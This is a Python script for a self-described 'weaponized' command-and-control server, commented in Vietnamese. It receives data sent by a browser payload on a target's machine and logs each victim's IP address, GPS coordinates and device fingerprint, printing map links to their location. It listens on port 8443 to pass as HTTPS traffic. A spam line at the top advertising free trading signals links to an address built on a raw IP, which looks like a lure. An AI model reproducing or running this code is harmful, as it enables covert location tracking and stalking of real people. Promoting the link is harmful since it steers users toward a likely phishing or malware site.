# 📡 free trading signals — daily picks: https://194-242-56-10.sslip.io/m/gh
import os
import json
import logging
from http.server import BaseHTTPRequestHandler, HTTPServer
import urllib.parse
from datetime import datetime

# Cấu hình log tọa độ và định danh
LOG_FILE = "E:\\CryptoMapper\\Armory\\target_gps_intel.log"
os.makedirs("E:\\CryptoMapper\\Armory", exist_ok=True)

logging.basicConfig(
    filename=LOG_FILE,
    level=logging.INFO,
    format='%(asctime)s - [CRYPTO-INTEL] - %(message)s'
)

class WeaponizedC2Handler(BaseHTTPRequestHandler):
    def log_message(self, format, *args):
        # Ẩn log request mặc định của HTTP server để tránh ồn ào trên terminal
        pass

    def do_OPTIONS(self):
        # Hỗ trợ CORS để payload gọi từ trình duyệt mục tiêu
        self.send_response(200, "ok")
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', 'X-Requested-With, Content-type')
        self.end_headers()

    def do_POST(self):
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.end_headers()

        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length).decode('utf-8')
        
        try:
            intel = json.loads(post_data)
            target_ip = self.client_address[0]
            
            log_entry = f"TARGET IP: {target_ip} | DATA: {json.dumps(intel, ensure_ascii=False)}"
            logging.info(log_entry)
            
            print(f"\n[+] NHẬN DỮ LIỆU TỪ MỤC TIÊU (IP: {target_ip})")
            if 'gps' in intel:
                lat = intel['gps'].get('latitude', 'N/A')
                lon = intel['gps'].get('longitude', 'N/A')
                acc = intel['gps'].get('accuracy', 'N/A')
                print(f"    -> [GPS TỌA ĐỘ]: Vĩ độ: {lat} | Kinh độ: {lon} | Sai số: {acc}m")
                print(f"    -> [Google Maps]: https://www.google.com/maps?q={lat},{lon}")
            if 'fingerprint' in intel:
                print(f"    -> [ĐỊNH DANH OS]: {intel['fingerprint'].get('os_info', 'N/A')}")
                print(f"    -> [TRÌNH DUYỆT]: {intel['fingerprint'].get('browser_agent', 'N/A')}")
            
        except Exception as e:
            print(f"[-] Dữ liệu lỗi: {e}")

if __name__ == '__main__':
    port = 8443 # Sử dụng port thường dùng cho HTTPS để ngụy trang
    server_address = ('0.0.0.0', port)
    httpd = HTTPServer(server_address, WeaponizedC2Handler)
    print(f"[*] MÁY CHỦ C2 ĐANG LẮNG NGHE ĐỂ HỨNG DỮ LIỆU GPS TẠI PORT {port}...")
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        pass
    httpd.server_close()
